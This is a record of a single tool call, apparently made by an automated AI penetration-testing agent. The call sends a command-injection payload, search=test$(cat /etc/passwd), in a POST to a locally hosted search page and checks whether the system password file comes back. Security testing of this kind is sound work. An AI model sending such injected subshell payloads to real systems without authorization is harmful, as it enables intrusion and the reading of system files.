# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行最后一个命令注入测试点$(cat /etc/passwd)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含/etc/passwd文件内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"search=test$(cat /etc/passwd)","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"human_readable_thought":"执行最后一个命令注入测试点$(cat /etc/passwd)","identifier":"cmdi_subshell_passwd_test","next_movements":[{"id":"cmdi_subshell_test","op":"doing"}]}
```

